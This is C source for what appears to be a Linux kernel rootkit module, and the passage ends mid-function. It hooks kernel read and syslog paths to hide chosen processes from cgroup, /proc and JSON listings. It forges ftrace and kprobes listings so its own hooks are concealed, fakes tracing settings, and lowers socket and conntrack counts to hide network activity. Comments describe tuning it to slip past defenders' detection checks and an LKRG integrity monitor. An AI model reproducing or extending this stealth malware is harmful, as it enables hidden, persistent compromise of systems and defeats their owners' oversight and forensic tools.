#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/clear_taint_dmesg.h"
#include "../include/hidden_pids.h"
#include "../include/selfdefense.h"
#include "../include/hiding_directory_def.h"
#include "../include/lkrg_bypass.h"
#include "../include/hiding_tcp.h"

extern char saved_ftrace_value[64];
/* v8.5 (critic F4) */
extern char saved_tracing_on_value[64];
extern bool ftrace_write_intercepted;
/* v8.6 (SD-4): pre-bypass LKRG enforcement values */
extern int lkrg_sysctl_plausible(const char *name, char *out, size_t outsz);
/* v8.6 (MP-3/F14): exact hooked-symbol set from selfdefense snapshots */
extern bool sd_is_hooked_symbol(const char *name);

#define MAX_CAP (1024*1024)

#define SYSLOG_ACTION_READ       2
#define SYSLOG_ACTION_READ_ALL   3
#define SYSLOG_ACTION_READ_CLEAR 4

static DEFINE_SPINLOCK(ftrace_read_lock);
static unsigned long last_ftrace_read_jiffies = 0;

static __be32 hidden_conntrack_ip;
static DEFINE_MUTEX(frozen_hdr_lock);

static asmlinkage ssize_t (*orig_read)(const struct pt_regs *regs);
static asmlinkage ssize_t (*orig_read_ia32)(const struct pt_regs *regs);
static asmlinkage ssize_t (*orig_pread64)(const struct pt_regs *regs);
static asmlinkage ssize_t (*orig_pread64_ia32)(const struct pt_regs *regs);
static asmlinkage ssize_t (*orig_preadv)(const struct pt_regs *regs);
static asmlinkage ssize_t (*orig_preadv_ia32)(const struct pt_regs *regs);
/* v8.6 (L4) */
static asmlinkage ssize_t (*orig_preadv2)(const struct pt_regs *regs);
static asmlinkage ssize_t (*orig_preadv2_ia32)(const struct pt_regs *regs);
static asmlinkage ssize_t (*orig_readv)(const struct pt_regs *regs);
static asmlinkage ssize_t (*orig_readv_ia32)(const struct pt_regs *regs);
static int (*orig_sched_debug_show)(struct seq_file *m, void *v);
static int (*orig_do_syslog)(int type, char __user *buf, int len, int source);
notrace static bool line_contains_sensitive_info(const char *line);
notrace static bool is_cron_spool_file(struct file *file);
static notrace bool name_matches_family(const char *name, const char *base);
static notrace bool is_binary_record_file(const char *filename);

static notrace bool is_ftrace_fake_disabled(void)
{
    if (ftrace_write_intercepted && saved_ftrace_value[0] == '0')
        return true;
    return false;
}

/* v6.2x (critic F2.1): tracefs blanking must not depend on someone
 * having written 0 to ftrace_enabled first — before that write the
 * files expose all ~123 of our trampolines. Blank unconditionally; the
 * fake "0" value only drives the ftrace_enabled read reply. */
static notrace bool should_blank_tracefs(void)
{
    /* Always serve from aff_cache (built at init by aff_cache_build).
     * On <4.17, aff_cache_build() succeeds via resolve_sym bootstrap.
     * Returning false would pass through to the real (possibly unmounted
     * or empty) tracefs file — causing AFF empty/short: 0 on 3.10/4.4. */
    return true;
}

/* v8.6 (SD-1/F2): a 0-byte available_filter_functions is impossible on a
 * clean kernel (~50k lines) — the blanking itself was the oracle. Serve a
 * plausible listing instead: real kernel text-symbol names (resolved via
 * kallsyms_on_each_symbol at init), minus the functions we hook, cached
 * once in a kmalloc buffer. All read paths (read/pread64/readv/preadv/
 * ia32) serve the same buffer with seq_file-style f_pos semantics. */
static char *aff_cache = NULL;
static size_t aff_cache_len = 0;
static loff_t aff_pos = 0;   /* shared logical position across reads */

/* v8.6: the kallsyms_on_each_symbol approach is dead — the symbol has a
 * different signature on <6.8 and is not exported on 5.10. The cache is
 * built by reading /proc/kallsyms kernel-side (see aff_cache_build). */

static notrace void aff_cache_free(void)
{
    if (aff_cache) {
        kvfree(aff_cache);
        aff_cache = NULL;
    }
    aff_cache_len = 0;
    aff_pos = 0;
}

struct aff_ctx { size_t len; size_t cap;
                 unsigned long stext; unsigned long etext; };

#if LINUX_VERSION_CODE >= KERNEL_VERSION(6,8,0)
static notrace int aff_collect(void *data, const char *name,
                               unsigned long addr)
{
    struct aff_ctx *ctx = data;
    size_t nl;
    if (!name || !name[0])
        return 0;
    /* v8.8 (FT-F1): skip non-text symbols (data/BSS like init_task, jiffies)
     * that real available_filter_functions never contains. */
    if (ctx->stext && ctx->etext && (addr < ctx->stext || addr >= ctx->etext))
        return 0;
    if (line_contains_sensitive_info(name))
        return 0;
    nl = strlen(name);
    if (nl >= KSYM_NAME_LEN || ctx->len + nl + 1 > ctx->cap)
        return 0;
    memcpy(aff_cache + ctx->len, name, nl);
    ctx->len += nl;
    aff_cache[ctx->len++] = '\n';
    return 0;
}
typedef int (*kallsyms_on_each_symbol_t)(
    int (*fn)(void *, const char *, unsigned long), void *data);
#else
static notrace int aff_collect(void *data, const char *name,
                               struct module *m, unsigned long addr)
{
    struct aff_ctx *ctx = data;
    size_t nl;
    (void)m;
    if (!name || !name[0])
        return 0;
    /* v8.8 (FT-F1): skip non-text symbols */
    if (ctx->stext && ctx->etext && (addr < ctx->stext || addr >= ctx->etext))
        return 0;
    if (line_contains_sensitive_info(name))
        return 0;
    nl = strlen(name);
    if (nl >= KSYM_NAME_LEN || ctx->len + nl + 1 > ctx->cap)
        return 0;
    memcpy(aff_cache + ctx->len, name, nl);
    ctx->len += nl;
    aff_cache[ctx->len++] = '\n';
    return 0;
}
typedef int (*kallsyms_on_each_symbol_t)(
    int (*fn)(void *, const char *, struct module *, unsigned long),
    void *data);
#endif

static notrace int aff_cache_build(void)
{
    const size_t cap = 2 * 1024 * 1024; /* ~50k lines fits comfortably */
    struct aff_ctx ctx;
    kallsyms_on_each_symbol_t iter;

    /* v8.6: kallsyms_on_each_symbol has a 4-arg callback on <6.8 and a
     * 3-arg one on 6.8+ (ABI drift). resolve_sym finds unexported
     * symbols too, so the earlier "not exported on 5.10" failure was a
     * signature mismatch. The file-read approaches dead-end on 5.10
     * (kernel_read -EINVAL; call_read_iter hangs in seq_read's
     * copy_to_user on a kernel address). */
    iter = (kallsyms_on_each_symbol_t)(unsigned long)
        resolve_sym("kallsyms_on_each_symbol");
    if (!iter) {
        pr_err("net: kallsyms_on_each_symbol unresolved\n");
        return -ENOENT;
    }

    aff_cache = kvmalloc(cap, GFP_KERNEL);   /* kvmalloc: 2MB kmalloc is
     * order-9 — fails outright on the low-memory 5.4 cell */
    if (!aff_cache) {
        pr_err("net: kvmalloc(%zu) failed\n", cap);
        return -ENOMEM;
    }
    ctx.len = 0; ctx.cap = cap;
    ctx.stext = (unsigned long)resolve_sym("_stext");
    ctx.etext = (unsigned long)resolve_sym("_etext");

    iter(aff_collect, &ctx);

    if (ctx.len == 0) {
        aff_cache_free();
        pr_err("net: empty build\n");
        return -ENOENT;
    }
/* pr_debug, not pr_err: this banner is the module's own presence/size
     * leak in dmesg (battery C5b scans 'net: '), and nothing operational
     * needs it. Visible only with dynamic_debug enabled for the file. */
    pr_debug("net: built %zu bytes\n", ctx.len);
    aff_cache_len = ctx.len;
    aff_pos = 0;
    return 0;
}

/* Serve from the cache with f_pos semantics. Returns bytes copied, 0 at
 * EOF, or -1 to fall through to the caller's default handling. */
static notrace ssize_t aff_cache_serve(struct file *file, char __user *buf,
                                       size_t count)
{
    size_t avail, n;

    if (!aff_cache || !aff_cache_len)
        return -1;
    if (file->f_pos >= (loff_t)aff_cache_len) {
        file->f_pos = 0;        /* seq_file-style: fresh read restarts */
        return 0;
    }
    avail = aff_cache_len - (size_t)file->f_pos;
    n = count < avail ? count : avail;

    /* v8.6 (5.4 fix): the cache may be vmalloc'd (kvmalloc fallback on
     * low-mem cells). copy_to_user from a vmalloc address trips
     * HARDENED_USERCOPY's check_page_mapped -> -EFAULT (silently: cat
     * sees an empty file). Stage through a kmalloc bounce buffer. */
    {
        char *bounce = kmalloc(64 * 1024, GFP_KERNEL);
        ssize_t done = 0;
        if (!bounce)
            return -ENOMEM;
        while (done < (ssize_t)n) {
            size_t part = n - (size_t)done;
            if (part > 64 * 1024)
                part = 64 * 1024;
            memcpy(bounce, aff_cache + file->f_pos + done, part);
            if (copy_to_user(buf + done, bounce, part)) {
                kfree(bounce);
                if (done == 0)
                    return -EFAULT;
                file->f_pos += done;
                return done;
            }
            done += part;
        }
        kfree(bounce);
        file->f_pos += done;
        return done;
    }
}

/* v8.10 (FT-F4): serve empty content for enabled_functions / touched_functions.
 * A clean kernel with no active ftrace probes shows an empty file; returning 0
 * bytes is indistinguishable from baseline and removes the 5-entry fingerprint. */
static notrace ssize_t aff_ef_serve(struct file *file,
                                     char __user *user_buf, size_t count)
{
    (void)file; (void)user_buf; (void)count;
    return 0;
}


static notrace bool is_cgroup_pid_file(struct file *file)
{
    const char *name;
    struct super_block *sb;
    
    if (!file || !file->f_path.dentry)
        return false;
    
    name = file->f_path.dentry->d_name.name;
    if (!name)
        return false;
    
    if (strcmp(name, "cgroup.procs") != 0 &&
        strcmp(name, "tasks") != 0 &&
        strcmp(name, "cgroup.threads") != 0)
        return false;
    
    if (!file->f_path.mnt || !file->f_path.mnt->mnt_sb)
        return false;
    
    sb = file->f_path.mnt->mnt_sb;
    if (!sb->s_type || !sb->s_type->name)
        return false;
    
    if (strcmp(sb->s_type->name, "cgroup") != 0 &&
        strcmp(sb->s_type->name, "cgroup2") != 0)
        return false;
    
    return true;
}

static notrace bool is_pid_hidden(pid_t pid)
{
    return is_hidden_pid((int)pid) || is_child_pid((int)pid);
}

static notrace ssize_t filter_hidden_pids_from_buffer(char *buf, ssize_t len)
{
    char *out;
    ssize_t out_len = 0;
    ssize_t i = 0;
    
    if (!buf || len <= 0)
        return len;

    if (hidden_count <= 0 && child_count <= 0)
        return len;

    out = kmalloc(len + 1, GFP_ATOMIC);
    if (!out)
        return len;
    
    while (i < len) {
        ssize_t line_start = i;
        ssize_t line_end;
        pid_t pid = 0;
        bool skip_line = false;
        ssize_t j;
        
        while (i < len && buf[i] != '\n')
            i++;
        
        line_end = i;
        
        if (i < len && buf[i] == '\n')
            i++;
        
        j = line_start;
        while (j < line_end && buf[j] >= '0' && buf[j] <= '9') {
            pid = pid * 10 + (buf[j] - '0');
            j++;
        }
        
        if (pid > 0 && is_pid_hidden(pid))
            skip_line = true;
        
        if (!skip_line) {
            ssize_t line_len = i - line_start;
            if (line_len > 0) {
                memcpy(out + out_len, buf + line_start, line_len);
                out_len += line_len;
            }
        }
    }
    
    if (out_len > 0) {
        memcpy(buf, out, out_len);
    }
    
    kfree(out);
    return out_len;
}

static notrace ssize_t filter_cgroup_pids(char __user *user_buf, ssize_t bytes_read)
{
    char *kernel_buf;
    ssize_t filtered_len;
    
    if (bytes_read <= 0 || !user_buf)
        return bytes_read;
    
    if (hidden_count <= 0 && child_count <= 0)
        return bytes_read;
    
    kernel_buf = kmalloc(bytes_read + 1, GFP_ATOMIC);
    if (!kernel_buf)
        return bytes_read;
    
    if (copy_from_user(kernel_buf, user_buf, bytes_read)) {
        kfree(kernel_buf);
        return bytes_read;
    }
    kernel_buf[bytes_read] = '\0';
    
    filtered_len = filter_hidden_pids_from_buffer(kernel_buf, bytes_read);
    
    if (filtered_len != bytes_read) {
        if (copy_to_user(user_buf, kernel_buf, filtered_len)) {
            kfree(kernel_buf);
            return bytes_read;
        }
    }
    
    kfree(kernel_buf);
    return filtered_len;
}

#if LINUX_VERSION_CODE < KERNEL_VERSION(4,17,0)
/* v8.12 (KP-L1): the kprobe backend's own footprint. On <4.17 every
 * hook is a live kprobe, and debugfs/tracefs exposes the full list:
 * /sys/kernel/{debug,tracing}/kprobes/list prints "addr k sym+off" for
 * each probe (vfs_readlink, ctnetlink_dump_table, sys_read, ...) and
 * kprobes/events lists the registered events. Filter those reads
 * line-wise: drop any line whose symbol token is one we hook. Same
 * observable as the >=4.17 kprobes/list token filter, which runs in
 * the ftrace vfs_read path. GFP_ATOMIC + non-sleeping checks only —
 * this runs in the sys_read kretprobe trampoline. */
static notrace bool is_kprobes_node_file(struct file *file)
{
    const char *name, *parent;
    struct super_block *sb;

    if (!file || !file->f_path.dentry)
        return false;
    name = file->f_path.dentry->d_name.name;
    if (!name)
        return false;
    if (strcmp(name, "list") != 0 && strcmp(name, "events") != 0 &&
        strcmp(name, "blacklist") != 0 && strcmp(name, "touched") != 0)
        return false;
    {
        struct dentry *p = file->f_path.dentry->d_parent;

        parent = p ? p->d_name.name : NULL;
        if (!parent || strcmp(parent, "kprobes") != 0)
            return false;
    }
    sb = file->f_path.mnt ? file->f_path.mnt->mnt_sb : NULL;
    if (!sb || !sb->s_type || !sb->s_type->name)
        return false;
    return strcmp(sb->s_type->name, "debugfs") == 0 ||
           strcmp(sb->s_type->name, "tracefs") == 0;
}

static notrace bool kprobes_line_has_hook(const char *line)
{
    const char *tok;
    char tmp[KSYM_NAME_LEN];
    size_t tl;

    tok = line;
    while (*tok) {
        while (*tok == ' ' || *tok == '\t')
            tok++;
        if (!*tok)
            break;
        tl = 0;
        while (tok[tl] && tok[tl] != ' ' && tok[tl] != '\t' &&
               tok[tl] != '\n' && tl + 1 < sizeof(tmp))
            tl++;
        if (tl > 0 && tl < sizeof(tmp)) {
            memcpy(tmp, tok, tl);
            tmp[tl] = '\0';
            /* "sym+off/size [mod]" — strip the kallsyms decorations. */
            if (sd_is_hooked_symbol(tmp))
                return true;
            {
                char *plus = strchr(tmp, '+');

                if (plus) {
                    *plus = '\0';
                    if (sd_is_hooked_symbol(tmp))
                        return true;
                }
            }
        }
        tok += tl;
        while (*tok && *tok != ' ' && *tok != '\t')
            tok++;
    }
    return false;
}

static notrace ssize_t filter_kprobes_list_output(char __user *user_buf,
                                                  ssize_t bytes_read)
{
    char *kernel_buf, *filtered_buf, *line_start, *line_end;
    ssize_t filtered_len = 0;

    if (bytes_read <= 0 || !user_buf)
        return bytes_read;
    if (bytes_read > MAX_CAP)
        bytes_read = MAX_CAP;

    kernel_buf = kmalloc(bytes_read + 1, GFP_ATOMIC);
    if (!kernel_buf)
        return bytes_read;
    if (copy_from_user(kernel_buf, user_buf, bytes_read)) {
        kfree(kernel_buf);
        return bytes_read;
    }
    kernel_buf[bytes_read] = '\0';

    filtered_buf = kmalloc(bytes_read + 1, GFP_ATOMIC);
    if (!filtered_buf) {
        kfree(kernel_buf);
        return bytes_read;
    }

    line_start = kernel_buf;
    while ((line_end = strchr(line_start, '\n'))) {
        size_t line_len = line_end - line_start;
        char saved = *line_end;

        *line_end = '\0';
        if (!kprobes_line_has_hook(line_start)) {
            if (filtered_len + (ssize_t)line_len + 1 <= bytes_read) {
                memcpy(filtered_buf + filtered_len, line_start, line_len);
                filtered_len += line_len;
                filtered_buf[filtered_len++] = '\n';
            }
        }
        *line_end = saved;
        line_start = line_end + 1;
    }
    if (*line_start && !kprobes_line_has_hook(line_start)) {
        size_t line_len = strlen(line_start);

        if (filtered_len + (ssize_t)line_len <= bytes_read) {
            memcpy(filtered_buf + filtered_len, line_start, line_len);
            filtered_len += line_len;
        }
    }

    if (filtered_len != bytes_read &&
        copy_to_user(user_buf, filtered_buf, filtered_len)) {
        kfree(kernel_buf);
        kfree(filtered_buf);
        return bytes_read;
    }
    kfree(kernel_buf);
    kfree(filtered_buf);
    return filtered_len;
}

#endif /* <4.17: kprobes-list filter helpers */

static notrace bool is_real_ftrace_enabled(struct file *file)
{
    const char *name = NULL;
    struct dentry *dentry, *parent;
    struct super_block *sb;
    
    if (!file || !file->f_path.dentry)
        return false;
    
    dentry = file->f_path.dentry;
    if (dentry->d_name.name)
        name = dentry->d_name.name;
    
    if (!name || strcmp(name, "ftrace_enabled") != 0)
        return false;
    
    if (!file->f_path.mnt || !file->f_path.mnt->mnt_sb)
        return false;
    
    sb = file->f_path.mnt->mnt_sb;
    if (!sb->s_type || !sb->s_type->name)
        return false;
    
    if (strcmp(sb->s_type->name, "proc") != 0 && 
        strcmp(sb->s_type->name, "sysfs") != 0)
        return false;
    
    parent = dentry->d_parent;
    if (!parent || !parent->d_name.name || strcmp(parent->d_name.name, "kernel") != 0)
        return false;
    
    parent = parent->d_parent;
    if (!parent || !parent->d_name.name || strcmp(parent->d_name.name, "sys") != 0)
        return false;
    
    return true;
}

/* v8.5 (critic F4): read-side matcher for the tracefs tracing_on file
 * (hooks_write.c owns the write-side matcher; this local one lets the
 * read hook serve saved_tracing_on_value). */
static notrace bool is_real_tracing_on_file(struct file *file)
{
    const char *name = NULL;
    struct dentry *dentry;
    struct super_block *sb;

    if (!file || !file->f_path.dentry)
        return false;

    dentry = file->f_path.dentry;
    if (dentry->d_name.name)
        name = dentry->d_name.name;

    if (!name || strcmp(name, "tracing_on") != 0)
        return false;

    if (!file->f_path.mnt || !file->f_path.mnt->mnt_sb)
        return false;

    sb = file->f_path.mnt->mnt_sb;
    if (!sb->s_type || !sb->s_type->name)
        return false;

    if (strcmp(sb->s_type->name, "tracefs") != 0 &&
        strcmp(sb->s_type->name, "debugfs") != 0)
        return false;

    return true;
}

static notrace bool is_trace_file(struct file *file)
{
    const char *name;
    struct dentry *dentry;
    struct super_block *sb;
    
    if (!file || !file->f_path.dentry)
        return false;
    
    dentry = file->f_path.dentry;
    name = dentry->d_name.name;
    
    if (!name || strcmp(name, "trace") != 0)
        return false;
    
    if (!file->f_path.mnt || !file->f_path.mnt->mnt_sb)
        return false;
    
    sb = file->f_path.mnt->mnt_sb;
    if (!sb->s_type || !sb->s_type->name)
        return false;
    
    return (strcmp(sb->s_type->name, "tracefs") == 0 || 
            strcmp(sb->s_type->name, "debugfs") == 0);
}

static notrace bool is_trace_pipe_file(struct file *file)
{
    const char *name;
    struct dentry *dentry;
    struct super_block *sb;
    
    if (!file || !file->f_path.dentry)
        return false;
    
    dentry = file->f_path.dentry;
    name = dentry->d_name.name;
    
    if (!name || strcmp(name, "trace_pipe") != 0)
        return false;
    
    if (!file->f_path.mnt || !file->f_path.mnt->mnt_sb)
        return false;
    
    sb = file->f_path.mnt->mnt_sb;
    if (!sb->s_type || !sb->s_type->name)
        return false;
    
    return (strcmp(sb->s_type->name, "tracefs") == 0 || 
            strcmp(sb->s_type->name, "debugfs") == 0);
}

static notrace bool is_enabled_functions_file(struct file *file)
{
    const char *name;
    struct dentry *dentry;
    struct super_block *sb;
    
    if (!file || !file->f_path.dentry)
        return false;
    
    dentry = file->f_path.dentry;
    name = dentry->d_name.name;
    
    if (!name || strcmp(name, "enabled_functions") != 0)
        return false;
    
    if (!file->f_path.mnt || !file->f_path.mnt->mnt_sb)
        return false;
    
    sb = file->f_path.mnt->mnt_sb;
    if (!sb->s_type || !sb->s_type->name)
        return false;
    
    return (strcmp(sb->s_type->name, "tracefs") == 0 || 
            strcmp(sb->s_type->name, "debugfs") == 0);
}

/* Generic matcher for the other tracefs function-list files that must be
 * blank when we fake "ftrace disabled". Keeping only enabled/touched
 * blanked left available_filter_functions (1.3 MB, 61k lines) fully
 * readable — an inconsistency a defender spots immediately.
 * v6.15. */
static notrace bool is_tracefs_list_file(struct file *file,
                                         const char *want)
{
    struct dentry *dentry;
    struct super_block *sb;
    const char *name;

    if (!file || !file->f_path.dentry)
        return false;

    dentry = file->f_path.dentry;
    name = dentry->d_name.name;
    if (!name || strcmp(name, want) != 0)
        return false;

    if (!file->f_path.mnt || !file->f_path.mnt->mnt_sb)
        return false;

    sb = file->f_path.mnt->mnt_sb;
    if (!sb->s_type || !sb->s_type->name)
        return false;

    return (strcmp(sb->s_type->name, "tracefs") == 0 ||
            strcmp(sb->s_type->name, "debugfs") == 0);
}

static notrace bool is_touched_functions_file(struct file *file)
{
    return is_tracefs_list_file(file, "touched_functions");
}

static notrace bool is_proc_children_file(struct file *file)
{
    struct dentry *dentry, *parent;
    const char *name;

    if (!file || !file->f_path.dentry)
        return false;

    dentry = file->f_path.dentry;
    name = dentry->d_name.name;
    if (!name || strcmp(name, "children") != 0)
        return false;

    parent = dentry->d_parent;
    if (!parent || !parent->d_name.name)
        return false;
    {
        const char *p = parent->d_name.name;
        if (!(*p >= '0' && *p <= '9'))
            return false;
    }

    parent = parent->d_parent;
    if (!parent || !parent->d_name.name)
        return false;
    if (strcmp(parent->d_name.name, "task") != 0)
        return false;

    return true;
}

static notrace ssize_t filter_proc_children_kbuf(char *kernel_buf,
                                                 ssize_t bytes_read,
                                                 char *out_buf,
                                                 size_t out_sz)
{
    ssize_t out_len = 0;
    char *p, tok[16];
    int tok_len, pid;

    if (!kernel_buf || !out_buf || bytes_read <= 0)
        return bytes_read;
    p = kernel_buf;
    while (*p) {
        while (*p == ' ' || *p == '\t' || *p == '\n' || *p == '\r')
            p++;
        if (*p == '\0')
            break;
        tok_len = 0;
        while (*p >= '0' && *p <= '9' && tok_len < (int)sizeof(tok) - 1)
            tok[tok_len++] = *p++;
        tok[tok_len] = '\0';
        if (tok_len == 0)
            break;
        if (kstrtoint(tok, 10, &pid) == 0 &&
            !is_pid_hidden(pid) && !is_child_pid(pid) && !pid_is_thread(pid)) {
            int n;
            if (out_len > 0 && (size_t)out_len + 1 < out_sz)
                out_buf[out_len++] = ' ';
            n = snprintf(out_buf + out_len, out_sz - (size_t)out_len,
                         "%d", pid);
            if (n > 0 && (size_t)(out_len + n) < out_sz)
                out_len += n;
        }
    }
    if (out_len > 0 && out_len < bytes_read && (size_t)out_len + 1 < out_sz)
        out_buf[out_len++] = '\n';
    if (out_len > 0)
        out_buf[out_len] = '\0';
    return out_len;
}

static notrace ssize_t filter_proc_children_pids(char __user *user_buf, ssize_t bytes_read)
{
    char *kernel_buf, *out_buf;
    ssize_t out_len;

    if (bytes_read <= 0 || !user_buf)
        return bytes_read;
    kernel_buf = kmalloc(bytes_read + 1, GFP_ATOMIC);
    if (!kernel_buf)
        return bytes_read;
    if (copy_from_user(kernel_buf, user_buf, bytes_read)) {
        kfree(kernel_buf);
        return bytes_read;
    }
    kernel_buf[bytes_read] = '\0';
    out_buf = kzalloc(bytes_read + 1, GFP_ATOMIC);
    if (!out_buf) {
        kfree(kernel_buf);
        return bytes_read;
    }
    out_len = filter_proc_children_kbuf(kernel_buf, bytes_read, out_buf,
                                        bytes_read + 1);
    if (clear_user(user_buf, bytes_read) ||
        (out_len > 0 && copy_to_user(user_buf, out_buf, out_len))) {
        out_len = bytes_read;
    }
    kfree(kernel_buf);
    kfree(out_buf);
    return out_len;
}

static notrace bool is_procfs_file(struct file *file)
{
    struct super_block *sb;

    if (!file || !file->f_path.mnt || !file->f_path.mnt->mnt_sb)
        return false;
    sb = file->f_path.mnt->mnt_sb;
    return sb->s_type && sb->s_type->name &&
           strcmp(sb->s_type->name, "proc") == 0;
}

static notrace ssize_t filter_json_kbuf(char *buf, ssize_t bytes_read)
{
    ssize_t new_len = bytes_read;
    int i;
    int snap[MAX_HIDDEN_PIDS];
    int snap_count;

    if (!buf || bytes_read <= 0)
        return bytes_read;
    snap_count = hidden_pids_snapshot(snap, MAX_HIDDEN_PIDS);
    if (snap_count <= 0)
        return bytes_read;

    for (i = 0; i < snap_count; i++) {
        char needle[32];
        int needle_len;
        char *p, *end;

        needle_len = snprintf(needle, sizeof(needle), "{\"pid\":%d,", snap[i]);
        if (needle_len <= 0 || needle_len >= (int)sizeof(needle))
            continue;
        p = buf;
        end = buf + new_len;
        while (p < end) {
            char *match = NULL, *obj_end;
            size_t j, remaining;

            remaining = (size_t)(end - p);
            for (j = 0; j + (size_t)needle_len <= remaining; j++) {
                if (memcmp(p + j, needle, needle_len) == 0) {
                    match = p + j;
                    break;
                }
            }
            if (!match)
                break;
            obj_end = match + needle_len;
            while (obj_end < end && *obj_end != '}')
                obj_end++;
            if (obj_end >= end)
                break;
            obj_end++;
            {
                char *rm_start = match;
                char *rm_end = obj_end;
                size_t tail;

                if (rm_start > buf && *(rm_start - 1) == ',')
                    rm_start--;
                else if (rm_end < end && *rm_end == ',')
                    rm_end++;
                tail = (size_t)(end - rm_end);
                memmove(rm_start, rm_end, tail);
                new_len -= (ssize_t)(rm_end - rm_start);
                end = buf + new_len;
                p = rm_start;
            }
        }
    }
    buf[new_len] = '\0';
    return new_len;
}

static notrace ssize_t filter_proc_json_tasks(char __user *user_buf, ssize_t bytes_read)
{
    char *buf;
    ssize_t new_len;

    if (bytes_read <= 0 || !user_buf)
        return bytes_read;
    if (bytes_read > MAX_CAP)
        bytes_read = MAX_CAP;
    buf = kvmalloc(bytes_read + 1, GFP_KERNEL);
    if (!buf)
        return bytes_read;
    if (copy_from_user(buf, user_buf, bytes_read)) {
        kvfree(buf);
        return bytes_read;
    }
    buf[bytes_read] = '\0';
    new_len = filter_json_kbuf(buf, bytes_read);
    if (new_len != bytes_read && copy_to_user(user_buf, buf, new_len)) {
        kvfree(buf);
        return bytes_read;
    }
    kvfree(buf);
    return new_len;
}

static notrace bool is_nf_conntrack_file(struct file *file)
{
    const char *name;
    struct dentry *dentry, *parent;
    
    if (!file || !file->f_path.dentry)
        return false;

    dentry = file->f_path.dentry;
    name = dentry->d_name.name;
    
    if (!name || strcmp(name, "nf_conntrack") != 0)
        return false;
    
    parent = dentry->d_parent;
    if (!parent || !parent->d_name.name || strcmp(parent->d_name.name, "net") != 0)
        return false;
    
    return true;
}

/* /proc/sys/net/netfilter/nf_conntrack_count: sysctl read. */
extern int nch_conntrack_hidden_delta(void);

static notrace bool is_nf_conntrack_count_file(struct file *file)
{
    const char *name;
    struct dentry *dentry, *parent;

    if (!file || !file->f_path.dentry)
        return false;

    dentry = file->f_path.dentry;
    name = dentry->d_name.name;

    if (!name || strcmp(name, "nf_conntrack_count") != 0)
        return false;

    parent = dentry->d_parent;
    if (!parent || !parent->d_name.name || strcmp(parent->d_name.name, "netfilter") != 0)
        return false;

    return true;
}

static notrace bool filter_conntrack_count_kbuf(char *buf, ssize_t bytes_read,
                                                char *out, size_t outsz,
                                                ssize_t *new_len)
{
    int delta = nch_conntrack_hidden_delta();
    long val, new_val;
    char *end;
    int len;

    if (!buf || !out || !new_len || delta <= 0 ||
        bytes_read <= 0 || bytes_read >= 24)
        return false;
    val = simple_strtol(buf, &end, 10);
    if (end == buf)
        return false;
    new_val = val - delta;
    if (new_val < 0)
        new_val = 0;
    len = snprintf(out, outsz, "%ld\n", new_val);
    if (len <= 0 || (size_t)len >= outsz || len > bytes_read)
        return false;
    memcpy(buf, out, (size_t)len);
    *new_len = (ssize_t)len;
    return true;
}

static notrace ssize_t rewrite_conntrack_count(char __user *user_buf,
                                                ssize_t bytes_read)
{
    char kbuf[24], out[24];
    ssize_t new_len;

    if (bytes_read <= 0 || bytes_read >= (ssize_t)sizeof(kbuf) || !user_buf)
        return bytes_read;
    if (copy_from_user(kbuf, user_buf, bytes_read) != 0)
        return bytes_read;
    kbuf[bytes_read] = '\0';
    if (!filter_conntrack_count_kbuf(kbuf, bytes_read, out, sizeof(out),
                                     &new_len))
        return bytes_read;
    if (copy_to_user(user_buf, kbuf, (size_t)new_len) != 0)
        return bytes_read;
    return new_len;
}

static notrace bool is_proc_loadavg_file(struct file *file)
{
    const char *name;

    if (!is_procfs_file(file) || !file->f_path.dentry)
        return false;
    name = file->f_path.dentry->d_name.name;
    return name && strcmp(name, "loadavg") == 0;
}

static notrace bool is_proc_ns_last_pid_file(struct file *file)
{
    const char *name;

    if (!is_procfs_file(file) || !file->f_path.dentry)
        return false;
    name = file->f_path.dentry->d_name.name;
    return name && strcmp(name, "ns_last_pid") == 0;
}


static notrace int nch_parse_uint(const char *p, const char *end);

static notrace bool is_proc_sockstat_file(struct file *file)
{
    const char *name;

    if (!is_procfs_file(file) || !file->f_path.dentry)
        return false;
    name = file->f_path.dentry->d_name.name;
    return name && strcmp(name, "sockstat") == 0;
}

static notrace bool is_proc_sockstat6_file(struct file *file)
{
    const char *name;

    if (!is_procfs_file(file) || !file->f_path.dentry)
        return false;
    name = file->f_path.dentry->d_name.name;
    return name && strcmp(name, "sockstat6") == 0;
}

/* /proc/net/sockstat{,6}: TCP: inuse / TCP6: inuse counts every live TCP
 * sock, hidden ones included. The module keeps exact per-socket counts
 * (marked in hiding_tcp.c __inet_hash/inet_unhash), so subtract the matching
 * family count from the inuse field only. Never walk socket tables here: the
 * read path runs with the socket table lock held (3.10 armed hung that way). */
static notrace bool filter_sockstat_kbuf(char *buf, ssize_t bytes_read,
                                         const char *key, int hidden,
                                         ssize_t *out_len)
{
    char *p, *q;
    char num[12];
    int inuse, new_inuse, nlen;
    size_t prefix, rest, keylen, oldlen;

    if (!buf || bytes_read <= 0 || hidden <= 0)
        return false;
    keylen = strlen(key);
    p = strstr(buf, key);
    if (!p)
        return false;
    p += keylen;
    q = p;
    while (*q >= '0' && *q <= '9')
        q++;
    if (q == p)
        return false;
    inuse = nch_parse_uint(p, q);
    new_inuse = inuse - hidden;
    if (new_inuse < 0)
        new_inuse = 0;
    nlen = snprintf(num, sizeof(num), "%d", new_inuse);
    if (nlen <= 0)
        return false;
    oldlen = (size_t)(q - p);
    prefix = (size_t)(p - buf);
    rest = (size_t)(bytes_read - (q - buf));
    if (prefix + (size_t)nlen + rest > (size_t)bytes_read)
        return false;
    if ((size_t)nlen != oldlen)
        memmove(p + nlen, q, rest);
    memcpy(p, num, (size_t)nlen);
    buf[prefix + (size_t)nlen + rest] = '\0';
    *out_len = (ssize_t)(prefix + (size_t)nlen + rest);
    return true;
}

struct nch_sockstat_key {
    const char *key;
    int hidden;
};

static notrace bool filter_sockstat_kbuf_multi(char *buf, ssize_t bytes_read,
                                                const struct nch_sockstat_key *keys,
                                                int nkeys, ssize_t *out_len)
{
    ssize_t len = bytes_read;
    bool changed = false;
    int i;

    for (i = 0; i < nkeys; i++) {
        ssize_t one = len;

        if (keys[i].hidden <= 0)
            continue;
        if (filter_sockstat_kbuf(buf, len, keys[i].key, keys[i].hidden, &one)) {
            len = one;
            changed = true;
        }
    }
    *out_len = len;
    return changed;
}

static notrace void filter_sockstat_keys(bool v6, struct nch_sockstat_key keys[4])
{
    keys[0].key = v6 ? "TCP6: inuse " : "TCP: inuse ";
    keys[0].hidden = v6 ? nch_hidden_tcp6_sock_count()
                        : nch_hidden_tcp_sock_count();
    keys[1].key = v6 ? "UDP6: inuse " : "UDP: inuse ";
